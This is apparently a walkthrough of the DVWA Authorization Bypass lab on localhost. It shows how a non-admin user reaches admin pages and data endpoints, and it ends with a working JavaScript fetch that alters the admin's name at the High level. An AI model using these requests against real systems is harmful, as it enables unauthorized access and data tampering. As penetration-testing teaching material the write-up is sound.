# DVWA - Authorization Bypass

When developers have to build authorisation matrices into complex systems it is easy for them to miss adding the right checks in every place, especially those which are not directly accessible through a browser, for example API calls. As a tester, you need to be looking at every call a system makes and then testing it using every level of user to ensure that the checks are being carried out correctly. This can often be a long and boring task, especially with a large matrix with lots of different user types, but it is critical that the testing is carried out as one missed check could lead to an attacker gaining access to confidential data or functions.

Objective: test the user management system at all four security levels to identify any areas where authorization checks have been missed. The system is only designed to be accessed by the admin user.

## Security Level: Low

When logged in as admin, we can see the following page (at `/vulnerabilities/authbypass/`):

![alt text](pics/ab_lowSec1.png)

After logging in as `gordonb`, the tab to access the Authorization Bypass module is missing:

![alt text](pics/ab_lowSec2.png)

However, if we just manually access the module via the address bar, we are able to.

![alt text](pics/ab_lowSec3.png)

## Security Level: Medium

The exploit from the low level no longer works. Since the front end has been secured, we check if the backend is secured. Logging back in as admin and intercepting the request sent when we navigate to the module yields the following:

```
GET /vulnerabilities/authbypass/ HTTP/1.1
Host: localhost:4280
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Referer: http://localhost:4280/index.php
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=9f1c7b5a376eb527cf2421f7bc837080; security=low
Connection: keep-alive
```

```
GET /vulnerabilities/authbypass/get_user_data.php HTTP/1.1
Host: localhost:4280
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
sec-ch-ua-mobile: ?0
Accept: */*
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://localhost:4280/vulnerabilities/authbypass/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=9f1c7b5a376eb527cf2421f7bc837080; security=low
Connection: keep-alive
```

The first `GET` is for the HTML page. The second `GET` is for the actual data. If we navigate to the endpoint the second request was sent to, `/vulnerabilities/authbypass/get_user_data.php`, we get the user data:

![alt text](pics/ab_medSec1.png)

## Security Level: High

The `GET` endpoint is now secured. However, there is still one avenue we can check - the `POST` endpoint for updating user data. Intercepting the admin's traffic with Burp, we see the following request:

```
POST /vulnerabilities/authbypass/change_user_details.php HTTP/1.1
Host: localhost:4280
Content-Length: 46
sec-ch-ua-platform: "Windows"
Accept-Language: en-US,en;q=0.9
Accept: application/json
sec-ch-ua: "Chromium";v="145", "Not:A-Brand";v="99"
Content-Type: application/json
sec-ch-ua-mobile: ?0
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36
Origin: http://localhost:4280
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://localhost:4280/vulnerabilities/authbypass/
Accept-Encoding: gzip, deflate, br
Cookie: PHPSESSID=9f1c7b5a376eb527cf2421f7bc837080; security=high
Connection: keep-alive

{"id":5,"first_name":"Bob","surname":"ASmith"}
```

So we want to target `change_user_details.php`. We can also see the format for the JSON payload. We construct and execute a JS fetch:

```javascript
fetch('/vulnerabilities/authbypass/change_user_details.php', { 
    method: 'POST',
    headers: {
        'Accept': 'application/json',
        'Content-Type': 'application/json'
    },
    body: JSON.stringify({ 'id':1, "first_name": "You have been", "surname": "hacked" })
})
.then((response) => {
    if (!response.ok) {
        throw new Error(`HTTP error! status: ${response.status}`);
    }
    return response.json();
})
.then((data) => {
    console.log(data);
    return data;
})
.catch((error) => console.error('Fetch error:', error));
```

Which executes and returns 

```
{
    "result": "ok"
}
```

Checking in the admin, we see that the user has been updated:

![alt text](pics/ab_highSec1.png)

## Security Level: Impossible

On this level all the functions correctly check authorisation before allowing access to the data.